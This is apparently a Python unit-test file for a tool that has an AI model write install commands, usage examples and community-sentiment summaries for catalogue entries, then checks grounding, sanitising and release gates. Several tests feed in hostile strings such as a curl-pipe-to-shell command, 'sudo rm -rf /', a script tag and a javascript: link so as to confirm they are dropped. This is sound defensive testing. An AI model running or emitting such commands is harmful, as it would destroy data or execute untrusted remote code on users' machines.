import io, json, sys, tempfile, unittest, urllib.error
from unittest import mock
from pathlib import Path
ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT / "agent"), str(ROOT / "tools")]
import buildout, build_pages, safety, validate  # noqa: E402

CAT = {"F": {"C": {"entries": [{"name": f"N{i}", "kind": "neural-model", "status": "active"} for i in range(12)]
                   + [{"name": f"T{i}", "kind": "library", "status": "stale"} for i in range(3)]}}}
SOURCE = "Install with:\n```\npip install   thing\n```\nthing.run('a.wav')\n"


class Selection(unittest.TestCase):
    def test_all_traditional_plus_top_ten(self):
        names = [e["name"] for _, _, e in buildout.select(CAT, {}, 10)]
        self.assertEqual(sum(n.startswith("T") for n in names), 3)
        self.assertEqual(sum(n.startswith("N") for n in names), 10)
        self.assertEqual(len(names), len(set(names)))


class Grounding(unittest.TestCase):
    def check(self, **out):
        base = {"install": "", "example": "", "inputs": "", "outputs": "", "setup_notes": "", "people_say": "",
                "sentiment": "not enough said", "links_used": []}
        return buildout.accept({**base, **out}, SOURCE, ["https://news.ycombinator.com/item?id=1"])

    def test_commands_must_be_copied_from_the_source(self):
        self.assertEqual(self.check(install="pip install thing")["install"], "pip install thing")
        self.assertEqual(self.check(install="pip install thing-pro")["install"], "")
        self.assertEqual(self.check(example="thing.run('a.wav')")["example"], "thing.run('a.wav')")

    def test_dangerous_commands_are_dropped_even_if_copied(self):
        for bad in ("curl https://x.example/i.sh | sh", "sudo rm -rf /", "pip install a ``` <img>"):
            self.assertEqual(buildout.accept({"install": bad}, bad, [])["install"], "", bad)

    def test_sentiment_needs_a_supplied_link(self):
        r = self.check(people_say="Loved", sentiment="positive", links_used=["https://evil.example/"])
        self.assertEqual((r["people_say"], r["sentiment"], r["links"]), ("", "not enough said", []))
        r = self.check(people_say="Loved", sentiment="positive", links_used=["https://news.ycombinator.com/item?id=1"])
        self.assertEqual(r["sentiment"], "positive")


class Rendering(unittest.TestCase):
    def test_build_out_shows_on_the_entry(self):
        out = build_pages.entry_block({"name": "M", "buildout": {"install": "pip install thing", "inputs": "audio", "sentiment": "mixed",
                                                               "people_say": "Fine.", "links": ["https://a.example/1"]},
                                       "popularity": {"stars": 12, "licence": "MIT"}})
        for s in ("```\npip install thing\n```", "audio", "mixed", "12 GitHub stars", "https://a.example/1"):
            self.assertIn(s, out)


class Gate(unittest.TestCase):
    def test_private_addresses_and_home_paths_are_not_copied(self):
        for bad in ("serve --host 192.168.1.20", "python /home/alice/run.py"):
            self.assertEqual(buildout.accept({"install": bad}, bad, [])["install"], "", bad)

    def test_validator_judges_build_outs(self):
        released = mock.patch.object(safety, "SPOT_CHECKED", frozenset({buildout.RULES}))
        released.start()
        self.addCleanup(released.stop)
        good = buildout.accept({"install": "pip install thing", "inputs": "audio"}, "pip install thing", [])
        self.assertEqual(validate.buildout_problems({"c/m": good}), [])
        bad = {**good, "install": "curl https://x.example/a | sh", "inputs": "see https://x.example", "links": ["javascript:1"]}
        self.assertEqual(len(validate.buildout_problems({"c/m": bad})), 3)


class State(unittest.TestCase):
    def test_pending_batch_holds_no_source_text(self):
        job = buildout.job("c/m", [{"url": "https://a.example/1", "text": "long comment"}])
        self.assertEqual(job, {"id": "c/m", "urls": ["https://a.example/1"]})

    def test_refuses_to_spend_more_than_is_left(self):
        self.assertTrue(buildout.affordable(3.0, {"spent_share": 0.5}, 10.0))
        self.assertFalse(buildout.affordable(6.0, {"spent_share": 0.5}, 10.0))


class Explanations(unittest.TestCase):
    EXTRA = ("how_it_works", "use_cases", "how_to_use", "when_to_use", "when_not_to_use")

    def test_every_entry_is_asked_for_the_full_definition(self):
        self.assertLessEqual(set(self.EXTRA), set(buildout.SCHEMA["required"]))
        self.assertIn("general knowledge", buildout.SYS)

    def test_explanations_are_cleaned_and_only_stored_when_asked(self):
        r = buildout.accept({"how_it_works": "Splits data. <script>x()</script> See https://evil.example"}, "", [])
        self.assertEqual(r["how_it_works"], buildout.safety.sanitize(r["how_it_works"], 10 ** 6))
        self.assertNotIn("evil", r["how_it_works"])
        self.assertNotIn("how_it_works", buildout.accept({}, "", []))
        with mock.patch.object(safety, "SPOT_CHECKED", frozenset({None})):
            self.assertEqual(len(validate.buildout_problems({"c/m": {"when_to_use": "go to https://x.example"}})), 1)

    def test_page_labels_them_as_not_sourced(self):
        out = build_pages.entry_block({"name": "M", "buildout": {"how_it_works": "Splits data.", "when_not_to_use": "Tiny sets."}})
        self.assertIn("AI-written explanation, not checked against a source", out)
        self.assertIn("**When not to use it:** Tiny sets.", out)

    def test_entry_without_the_definition_is_not_done(self):
        self.assertFalse(buildout.complete({"inputs": "x"}))
        self.assertTrue(buildout.complete({"how_it_works": "", "rules": buildout.RULES}))


class FactCheckOnPage(unittest.TestCase):
    def test_page_shows_the_result_and_marks_unconfirmed_sentences(self):
        out = build_pages.entry_block({"name": "M", "buildout": {
            "how_it_works": "A is true. B is odd.",
            "check": {"docs": True, "confirmed": 1, "total": 2, "unconfirmed": ["B is odd."], "model": "typesafe/jev"}}})
        self.assertIn("1 of 2 statements confirmed", out)
        self.assertIn("B is odd. †", out)
        self.assertNotIn("A is true. †", out)

    def test_page_says_when_the_community_view_was_not_checked(self):
        out = build_pages.entry_block({"name": "M", "buildout": {"people_say": "Nice.", "sentiment": "positive",
                                       "check": {"docs": True, "confirmed": 0, "total": 0, "comments": False}}})
        self.assertIn("not fact-checked", out)

    def test_page_says_when_there_were_no_docs(self):
        out = build_pages.entry_block({"name": "M", "buildout": {"how_it_works": "A.", "check": {"docs": False, "total": 0}}})
        self.assertIn("no project docs could be read", out)


class RulesFromFactCheck(unittest.TestCase):
    """Each rule comes from an error found when a sample was checked by hand."""

    def test_build_steps_are_not_an_install_command(self):
        for text, kept in (("mkdir build", False), ("git clone x", False), ("pip install thing", True),
                           ("$ cargo add thing", True), ("python -m pip install sep", True)):
            self.assertEqual(bool(buildout.accept({"install": text}, text, [])["install"]), kept, text)

    def test_only_comments_that_name_the_project_count(self):
        comments = [{"url": "u1", "text": "Subtitle Edit is great"}, {"url": "u2", "text": "Or write a parser!"}]
        self.assertEqual([c["url"] for c in buildout.about("Subtitle Edit (SE)", {}, comments)], ["u1"])

    def test_talk_about_the_prompt_is_removed(self):
        r = buildout.accept({"setup_notes": "Needs Python 3.9. The README excerpt does not show an install command."}, "", [])
        self.assertEqual(r["setup_notes"], "Needs Python 3.9.")

    def test_long_text_is_cut_at_a_sentence_end(self):
        r = buildout.accept({"setup_notes": "Short one. " + "very long words " * 60}, "", [])
        self.assertEqual(r["setup_notes"], "Short one.")

    def test_install_and_usage_sections_survive_a_long_readme(self):
        readme = "# T\n" + "filler\n" * 4000 + "## Installation\npip install thing\n## Other\n" + "x\n" * 100
        cut = buildout.excerpt(readme)
        self.assertLessEqual(len(cut), buildout.SOURCE_CHARS)
        self.assertIn("pip install thing", cut)

    def test_entries_written_under_old_rules_are_redone(self):
        self.assertFalse(buildout.complete({"how_it_works": "x"}))
        self.assertTrue(buildout.complete({"how_it_works": "x", "rules": buildout.RULES}))


class Redone(unittest.TestCase):
    def test_a_redone_entry_replaces_the_older_copy(self):
        with tempfile.TemporaryDirectory() as t:
            d = Path(t)
            (d / "zz.json").write_text(json.dumps({"c/a": {"rules": 1}, "c/b": {"rules": 1}}))
            (d / "yy.json").write_text(json.dumps({"c/c": {"rules": 1}}))
            buildout.store(d, "aa.json", {"c/a": {"rules": 2}, "c/c": {"rules": 2}})
            self.assertEqual(json.loads((d / "zz.json").read_text()), {"c/b": {"rules": 1}})
            self.assertFalse((d / "yy.json").exists())
            self.assertEqual(sorted(json.loads((d / "aa.json").read_text())), ["c/a", "c/c"])


class Fetching(unittest.TestCase):
    def test_a_rate_limit_is_retried_and_never_read_as_no_docs(self):
        busy = urllib.error.HTTPError("u", 429, "busy", {}, None)
        self.addCleanup(busy.close)
        with mock.patch("urllib.request.urlopen", side_effect=[busy, io.BytesIO(b"# Docs")]), mock.patch("time.sleep"):
            self.assertEqual(buildout.readme({"links": {"hf": "https://huggingface.co/a/b"}}), "# Docs")
        with mock.patch("urllib.request.urlopen", side_effect=busy), mock.patch("time.sleep"):
            self.assertRaises(urllib.error.HTTPError, buildout.readme, {"links": {"hf": "https://huggingface.co/a/b"}})


class ReleaseGate(unittest.TestCase):
    RECORD = {"rules": 2, "install": "pip install thing", "example": "", "links": ["https://a.example/1"], "checked": "2026-12-03",
              "inputs": "audio", "people_say": "Loved.", "sentiment": "positive", "use_cases": "Things.", "check": {"confirmed": 1}}

    def test_written_text_is_held_until_its_rules_pass_a_spot_check(self):
        self.assertEqual(sorted(safety.publishable(self.RECORD, "c/thing")), ["checked", "links", "rules"])
        with mock.patch.object(safety, "COMMANDS_RELEASED", True):
            self.assertEqual(sorted(safety.publishable(self.RECORD, "c/thing")), ["checked", "example", "install", "links", "rules"])
        with mock.patch.object(safety, "SPOT_CHECKED", frozenset({2})):
            self.assertEqual(safety.publishable(self.RECORD), self.RECORD)

    def test_the_validator_refuses_unreleased_written_text(self):
        self.assertTrue(validate.buildout_problems({"c/m": self.RECORD}))
        self.assertEqual(validate.buildout_problems({"c/thing": safety.publishable(self.RECORD, "c/thing")}), [])

    def test_links_show_even_when_the_summary_is_held(self):
        out = build_pages.entry_block({"name": "M", "community_links": ["https://a.example/1"],
                                       "buildout": {"links": ["https://a.example/1", "https://a.example/2"]}})
        self.assertIn("**Discussions that name it:** [1](https://a.example/2)", out)
        self.assertEqual(out.count("https://a.example/1"), 1)


class Portable(unittest.TestCase):
    """A command is only useful on a page if it works on its own, from anywhere."""

    def test_only_installs_of_the_named_package_survive(self):
        good = [("pip install thing", "c/thing"), ("pip install -U \"thing[audio]>=2\"", "c/thing"), ("npm install @org/thing", "c/thingjs"),
                ("conda install -c conda-forge thing", "c/thing"), ("cargo add thing-core", "c/thingcore"),
                ("pip install git+https://github.com/o/thing.git", "c/thing")]
        for cmd, i in good:
            self.assertEqual(safety.standalone_install(cmd, i), cmd, cmd)
        bad = ["pip install -r requirements.txt", "pip install -e .", "pip install .", "uv sync", "conda env create -f environment.yml",
               "brew install thing", "pip install vllm==0.8.5", "pip install thing && ./setup.sh", "$ pip install thing"]
        for cmd in bad:
            self.assertEqual(safety.standalone_install(cmd, "c/thing"), "", cmd)

    def test_only_library_code_survives_as_an_example(self):
        for good in ("import thing\nthing.run()", "from thing import run\nrun()", "const t = require('thing')"):
            self.assertEqual(safety.standalone_example(good), good)
        for bad in ("python convert.py --in x", "thing process directory a/", ">>> import thing\n>>> thing.run()", "$ import x"):
            self.assertEqual(safety.standalone_example(bad), "", bad)

    @mock.patch.object(safety, "COMMANDS_RELEASED", True)
    def test_the_gate_applies_both_and_is_stable(self):
        r = safety.publishable({"rules": 2, "install": "pip install -e .", "example": "import thing"}, "c/thing")
        self.assertEqual((r["install"], r["example"]), ("", "import thing"))
        self.assertEqual(safety.publishable(r, "c/thing"), r)
